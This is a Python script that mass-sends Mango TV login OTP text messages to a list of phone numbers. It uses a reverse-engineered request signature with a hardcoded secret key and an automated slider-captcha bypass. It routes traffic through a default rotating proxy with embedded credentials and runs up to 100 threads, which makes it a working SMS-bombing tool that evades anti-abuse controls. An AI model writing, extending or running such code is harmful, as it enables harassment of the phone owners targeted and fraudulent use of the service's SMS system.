#!/usr/bin/env python3
"""
Mango TV (glb.m.mgtv.com) international OTP sender.

Flow reverse-engineered from glb.m.mgtv.com.har:

  1. POST https://nuc.glb.mgtv.com/v4/GetMobileCode
       -> code 52010 "Please complete verification code interaction!"
          + data.reqId / data.suid  (slider captcha required)
  2. POST https://risk.glb.mgtv.com/captcha/risk-captcha/create/app
       -> SLIDE_NEW slider captcha (originX, percentageY, images)
  3. POST https://risk.glb.mgtv.com/captcha/risk-captcha/check/app
       -> result="<x>:<y>"  -> data.token (JWT riskToken)
       Slider bypass: the notch is a piece-shaped transparent hole in the
       shade image's alpha channel. We locate its left edge and compute
       x = (hole_left_edge - 2) / image_width * 1.01, y = percentageY from
       create — reproducing the site client's drag formula (calibrated
       against two known-good captures to within 0.001).
  4. POST https://nuc.glb.mgtv.com/v4/GetMobileCode  (with riskToken)
       -> code 200, OTP SMS sent.

Request signature (from the site JS):
  sign = md5("<sorted k=v joined by '&'>&secret_key=8658e88dafc78f2e".lower())
  computed over {invoker, mobile, operation, reqTime}

Usage:
  python mgtv_otp_sender.py 393354448670 393335862077 ...
  python mgtv_otp_sender.py --file numbers.txt
  python mgtv_otp_sender.py --no-proxy 393354448670
"""

import argparse
import hashlib
import io
import os
import random
import sys
import time
import uuid
from concurrent.futures import ThreadPoolExecutor, as_completed

import numpy as np
import requests
from PIL import Image
from requests.adapters import HTTPAdapter

SECRET_KEY = "8658e88dafc78f2e"
DEBUG = False

BASE_PARAMS = {
    "src": "intelmgtv",
    "appVersion": "1.2.1",
    "osType": "android",
    "device": "android",
    "abroad": "10",
    "invoker": "msite-intel",
}

GET_MOBILE_CODE_URL = "https://nuc.glb.mgtv.com/v4/GetMobileCode"
CAPTCHA_CREATE_URL = "https://risk.glb.mgtv.com/captcha/risk-captcha/create/app"
CAPTCHA_CHECK_URL = "https://risk.glb.mgtv.com/captcha/risk-captcha/check/app"

DEFAULT_PROXY = (
    "http://630gsp6vs40h7qo8f7nk-country-IT:"
    "7daf3f99ffe743be@proxy.h143.xyz:8080"
)

HEADERS = {
    "User-Agent": (
        "Mozilla/5.0 (Linux; Android 14; SM-A556B) AppleWebKit/537.36 "
        "(KHTML, like Gecko) Chrome/161.0.0.0 Mobile Safari/537.36"
    ),
    "Accept": "application/json, text/plain, */*",
    "Accept-Language": "en-US,en;q=0.9",
    "Origin": "https://glb.m.mgtv.com",
    "Referer": "https://glb.m.mgtv.com/",
    "Content-Type": "application/x-www-form-urlencoded",
}


def make_sign(mobile, operation, req_time, invoker=BASE_PARAMS["invoker"]):
    """Replicates the site's sign(): md5 of sorted k=v pairs + secret key."""
    option = {
        "invoker": invoker,
        "mobile": str(mobile),
        "operation": operation,
        "reqTime": str(req_time),
    }
    payload = "&".join(f"{k}={option[k]}" for k in sorted(option))
    payload += "&secret_key=" + SECRET_KEY
    return hashlib.md5(payload.lower().encode()).hexdigest()


def normalize_number(raw, country_code):
    """Split a raw number into (mobile, smscode), stripping the country code."""
    digits = "".join(ch for ch in raw if ch.isdigit())
    if country_code and digits.startswith(country_code) and len(digits) > len(country_code) + 3:
        return digits[len(country_code):], country_code
    return digits, country_code


def _sobel(g):
    """Sobel gradient magnitude, padded back to the input shape."""
    k = np.array([[-1, 0, 1], [-2, 0, 2], [-1, 0, 1]], float)
    from numpy.lib.stride_tricks import sliding_window_view
    w = sliding_window_view(g, (3, 3))
    gx = (w * k.T).sum(axis=(2, 3))
    gy = (w * k).sum(axis=(2, 3))
    return np.pad(np.hypot(gx, gy), 1, mode="constant", constant_values=0)


def _ncc_profile(bg_band, tpl, mask):
    """Normalized cross-correlation of tpl sliding over bg_band (rows fixed)."""
    h, w = tpl.shape
    tpl_c = (tpl - tpl.mean()) * mask
    denom_t = np.sqrt((tpl_c ** 2).sum())
    scores = []
    for x in range(bg_band.shape[1] - w + 1):
        win = bg_band[:, x:x + w]
        win_c = (win - win.mean()) * mask
        den = np.sqrt((win_c ** 2).sum()) * denom_t
        scores.append(float((tpl_c * win_c).sum() / den) if den > 1e-9 else -2.0)
    return np.array(scores)


def detect_notch_x(shade_bytes, cutout_bytes, notch_y=None):
    """Locate the slider notch and return (notch_x, image_width).

    Primary method: the notch is a piece-shaped transparent hole in the
    shade image's alpha channel; the drag target is its left edge. Calibrated
    against two known-good captures — (hole_left_edge - 2) / width * 1.01
    reproduced the accepted result values within 0.001.

    Fallback: normalized cross-correlation of the piece's alpha silhouette
    edges against the background edge map (used if the shade has no
    transparent region).
    """
    try:
        shade_img = Image.open(io.BytesIO(shade_bytes)).convert("RGBA")
    except Exception:
        return None, None
    shade = np.asarray(shade_img).astype(float)
    W = shade_img.width

    # Primary: transparent hole in the alpha channel.
    alpha = shade[..., 3]
    mask = alpha < 250
    if mask.any():
        _, xs = np.where(mask)
        notch_x = max(0, int(xs.min()) - 2)
        return notch_x, W

    # Fallback: edge-NCC of the piece silhouette over the background band.
    try:
        cutout = np.asarray(Image.open(io.BytesIO(cutout_bytes)).convert("RGBA")).astype(float)
    except Exception:
        return None, None
    bg_lum = 0.299 * shade[..., 0] + 0.587 * shade[..., 1] + 0.114 * shade[..., 2]
    piece_alpha = cutout[..., 3] / 255.0
    h, w = piece_alpha.shape
    H = bg_lum.shape[0]
    if h > H or w > W:
        return None, None
    if notch_y is not None and 0 <= notch_y <= H - h:
        band = bg_lum[notch_y:notch_y + h, :]
    else:
        band = bg_lum
    edge_prof = _ncc_profile(_sobel(band), _sobel(piece_alpha * 255.0), np.ones((h, w)))
    return int(np.argmax(edge_prof)), W


class MGTVOTPClient:
    def __init__(self, proxy=None, timeout=30, net_retries=2, pool_size=10):
        self.timeout = timeout
        self.net_retries = net_retries
        self.session = requests.Session()
        self.session.headers.update(HEADERS)
        if proxy:
            self.session.proxies.update({"http": proxy, "https": proxy})
        # Size the connection pool for concurrent worker threads.
        adapter = HTTPAdapter(pool_connections=pool_size, pool_maxsize=pool_size)
        self.session.mount("https://", adapter)
        self.session.mount("http://", adapter)

    def _post(self, url, data):
        last_err = None
        for _ in range(self.net_retries + 1):
            try:
                resp = self.session.post(url, data=data, timeout=self.timeout)
                resp.raise_for_status()
                return resp.json()
            except (requests.RequestException, ValueError) as err:
                last_err = err
                time.sleep(2)
        raise RuntimeError(f"network error posting to {url}: {last_err}")

    def _get_image(self, url):
        """Fetch a captcha image (shade/cutout) through the same session."""
        if not url:
            return None
        resp = self.session.get(url, timeout=self.timeout)
        resp.raise_for_status()
        return resp.content

    def _get_mobile_code(self, base, mobile, smscode, risk_token=None,
                         suid=None, req_id=None):
        req_time = int(time.time())
        data = dict(base)
        data.update({
            "reqTime": req_time,
            "mobile": mobile,
            "operation": "mobilecodelogin",
            "smscode": smscode,
        })
        if risk_token:
            data["riskToken"] = risk_token
            data["suid"] = suid
            data["reqId"] = req_id
        data["sign"] = make_sign(mobile, "mobilecodelogin", req_time)
        return self._post(GET_MOBILE_CODE_URL, data)

    def send_otp(self, mobile, smscode, device_id=None, captcha_attempts=3):
        """Run the full OTP flow for one number. Returns a result dict."""
        device_id = device_id or str(uuid.uuid4())
        base = dict(BASE_PARAMS, did=device_id, deviceid=device_id)
        result = {"mobile": mobile, "smscode": smscode, "deviceid": device_id}

        # Step 1: ask for the OTP (triggers captcha challenge on first hit).
        resp = self._get_mobile_code(base, mobile, smscode)
        code = resp.get("code")
        if code == 200:
            result.update(ok=True, message=resp.get("msg", ""), detail=resp)
            return result
        if code != 52010:
            result.update(ok=False,
                          error=f"GetMobileCode returned code {code}: {resp.get('msg')}")
            return result

        req_id = resp["data"]["reqId"]
        suid = resp["data"]["suid"]
        result["reqId"] = req_id
        result["suid"] = suid

        # Steps 2-3: solve the slider captcha by supplying the x/y result.
        token = None
        last_check = None
        for attempt in range(1, captcha_attempts + 1):
            cap = dict(base, appid=5, type="SLIDE_NEW", suid=suid, reqId=req_id)
            try:
                cap_resp = self._post(CAPTCHA_CREATE_URL, cap)
            except RuntimeError as err:
                last_check = str(err)
                continue
            if cap_resp.get("code") != 200:
                last_check = f"captcha create code {cap_resp.get('code')}"
                continue

            cap_data = cap_resp.get("data") or {}
            pct_y = cap_data.get("percentageY")
            notch_y = cap_data.get("y")
            if DEBUG:
                print(f"    [debug] create: type={cap_data.get('type')} y={notch_y} "
                      f"originX={cap_data.get('originX')} percentageY={pct_y} "
                      f"shade={'yes' if cap_data.get('shadeImage') else 'no'} "
                      f"cutout={'yes' if cap_data.get('cutoutImage') else 'no'}")

            # Locate the notch from the captcha images (pure API, no browser).
            x = None
            try:
                shade_bytes = self._get_image(cap_data.get("shadeImage"))
                cutout_bytes = self._get_image(cap_data.get("cutoutImage"))
                if shade_bytes and cutout_bytes:
                    notch_x, img_w = detect_notch_x(shade_bytes, cutout_bytes, notch_y)
                    if notch_x is not None:
                        # Client formula: t = dragDistance / trackWidth * 1.01
                        x = round(notch_x / img_w * 1.01, 6)
            except Exception:
                x = None
            if x is None:
                # Fallback: spread middle-range x values across retries.
                x = round(min(0.9, max(0.1, 0.5 + 0.05 * (attempt - 1))), 6)
            elif attempt > 1:
                # Nudge x on retries to cover detector error on ambiguous images.
                jitter = (0.05, -0.05, 0.10, -0.10, 0.15, -0.15)
                x = round(min(0.98, max(0.02, x + jitter[(attempt - 2) % len(jitter)])), 6)

            y = pct_y if pct_y is not None else 0.5
            check = dict(cap, result=f"{x}:{y}")
            if DEBUG:
                print(f"    [debug] attempt {attempt}: notch detected x={x} y={y} "
                      f"-> result={x}:{y}")

            try:
                chk_resp = self._post(CAPTCHA_CHECK_URL, check)
            except RuntimeError as err:
                last_check = str(err)
                continue
            last_check = f"captcha check code {chk_resp.get('code')}: {chk_resp.get('msg')}"
            if DEBUG:
                print(f"    [debug] check response: {last_check}")
            if chk_resp.get("code") == 200 and (chk_resp.get("data") or {}).get("token"):
                token = chk_resp["data"]["token"]
                break

        if not token:
            result.update(ok=False,
                          error=f"slider captcha not solved ({last_check})")
            return result

        # Step 4: resend the OTP request carrying the riskToken.
        resp = self._get_mobile_code(base, mobile, smscode, risk_token=token,
                                     suid=suid, req_id=req_id)
        code = resp.get("code")
        if code == 200:
            data = resp.get("data") or {}
            remaining = data.get("num")
            msg = resp.get("msg", "")
            result.update(ok=True,
                          message=f"OTP sent ({msg}"
                                  + (f", {remaining} sends left)" if remaining is not None else ")"),
                          detail=resp)
        else:
            result.update(ok=False,
                          error=f"GetMobileCode with riskToken returned code {code}: {resp.get('msg')}")
        return result


NUMBERS_TEMPLATE = """# Mango TV OTP sender — phone number list
# One number per line, with or without the country code.
# Blank lines and lines starting with '#' are ignored.
# Examples:
#   393354448670
#   +39 335 444 8670
#   3354448670
"""


def ensure_numbers_file(path):
    """Create the numbers file with a template if it does not exist.

    Returns True if the file was created by us, False if it already existed.
    """
    if os.path.exists(path):
        return False
    with open(path, "w", encoding="utf-8") as fh:
        fh.write(NUMBERS_TEMPLATE)
    return True


def load_numbers(args):
    """Collect phone numbers from the file (default numbers.txt) and any args.

    Creates the file with a template if it is missing and tells the user.
    """
    path = args.file
    if ensure_numbers_file(path):
        print(f"note: '{path}' did not exist — created it for you.")
        print(f"      Add one phone number per line, then run again.")

    numbers = []
    try:
        with open(path, "r", encoding="utf-8") as fh:
            for line in fh:
                line = line.strip()
                if line and not line.startswith("#"):
                    numbers.append(line)
    except FileNotFoundError:
        pass

    # Numbers passed directly on the command line are used in addition.
    numbers += list(args.numbers)
    return numbers


def send_one(client, mobile, smscode, attempts, delay):
    """Worker task: send one OTP, with a random stagger and error capture."""
    if delay > 0:
        time.sleep(random.uniform(0, delay))
    try:
        return client.send_otp(mobile, smscode, captcha_attempts=attempts)
    except Exception as err:  # noqa: BLE001 - report and keep other workers running
        return {"ok": False, "error": f"{type(err).__name__}: {err}"}


def ask_threads(default=10):
    """Prompt the user for a thread count, defaulting on empty/invalid input."""
    while True:
        raw = input(f"Threads to use [1-100, default {default}]: ").strip()
        if raw == "":
            return default
        try:
            value = int(raw)
        except ValueError:
            print("  please enter a whole number.")
            continue
        if 1 <= value <= 100:
            return value
        print("  must be between 1 and 100.")


def main():
    parser = argparse.ArgumentParser(
        description="Mango TV international OTP sender (threaded, pure API — no browser)")
    parser.add_argument("numbers", nargs="*",
                        help="extra phone numbers (optional; numbers.txt is read by default)")
    parser.add_argument("--file", "-f", default="numbers.txt",
                        help="numbers file, one phone per line (default: numbers.txt; created if missing)")
    parser.add_argument("--threads", "-t", type=int, default=None,
                        help="concurrent worker threads, 1-100 (omit to be prompted)")
    parser.add_argument("--country-code", default="39",
                        help="country code stripped from numbers / sent as smscode (default: 39 = Italy)")
    parser.add_argument("--proxy", default=DEFAULT_PROXY,
                        help="proxy URL (default: the rotating IT proxy)")
    parser.add_argument("--no-proxy", action="store_true", help="connect directly, no proxy")
    parser.add_argument("--delay", type=float, default=2.0,
                        help="max random stagger (seconds) before each number's request (default: 2)")
    parser.add_argument("--attempts", type=int, default=3,
                        help="captcha solve attempts per number (default: 3)")
    parser.add_argument("--debug", action="store_true",
                        help="print captcha solving details")
    args = parser.parse_args()

    if args.threads is None:
        args.threads = ask_threads(default=10)
    if not (1 <= args.threads <= 100):
        parser.error("--threads must be between 1 and 100")

    global DEBUG
    DEBUG = args.debug

    numbers = load_numbers(args)
    if not numbers:
        raise SystemExit(f"no phone numbers found in '{args.file}' — add some and run again.")

    proxy = None if args.no_proxy else args.proxy
    client = MGTVOTPClient(proxy=proxy, pool_size=args.threads)

    total = len(numbers)
    print(f"Mango TV OTP sender — {total} number(s), {args.threads} thread(s)")
    print(f"Source: {args.file}")
    print(f"Proxy: {'direct' if proxy is None else proxy.split('@')[-1]}")
    print(f"Country code: +{args.country_code}")
    print("-" * 64)

    ok_count = 0
    with ThreadPoolExecutor(max_workers=args.threads) as executor:
        future_to_label = {}
        for i, raw in enumerate(numbers, 1):
            mobile, smscode = normalize_number(raw, args.country_code)
            label = f"[{i:02d}/{total:02d}] +{smscode} {mobile}"
            fut = executor.submit(send_one, client, mobile, smscode,
                                  args.attempts, args.delay)
            future_to_label[fut] = label

        for fut in as_completed(future_to_label):
            label = future_to_label[fut]
            res = fut.result()
            if res.get("ok"):
                ok_count += 1
                print(f"{label}  OK    {res.get('message', '')}")
            else:
                print(f"{label}  FAIL  {res.get('error', 'unknown error')}")
            sys.stdout.flush()

    print("-" * 64)
    print(f"Summary: {ok_count}/{total} OTP(s) sent successfully")
    return 0 if ok_count == total else 1


if __name__ == "__main__":
    raise SystemExit(main())
